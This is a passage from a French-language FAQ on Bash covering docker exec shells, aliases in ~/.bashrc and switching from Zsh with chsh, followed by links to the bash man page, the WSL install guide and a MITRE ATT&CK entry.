Avec `docker exec -it <CONTAINER> bash`. Si la réponse indique que `bash` n'existe pas, l'image est réduite : utilisez `docker exec -it <CONTAINER> sh`.

### Comment créer un alias en Bash ?

Écrivez `alias ll='ls -la'`. Il reste valable jusqu'à la fermeture du terminal. Pour le garder, ajoutez la même ligne à la fin de `~/.bashrc` et ouvrez un nouveau terminal.

### Comment revenir à Bash si vous utilisez Zsh ?

Pour essayer, tapez `bash`, et avec `exit` vous revenez en arrière. Pour changer de shell de façon durable, utilisez `chsh -s /bin/bash`, puis quittez et rouvrez une session.

## Sources

- [bash(1) - Linux manual page](https://man7.org/linux/man-pages/man1/bash.1.html)
- [Install WSL - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Command and Scripting Interpreter: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
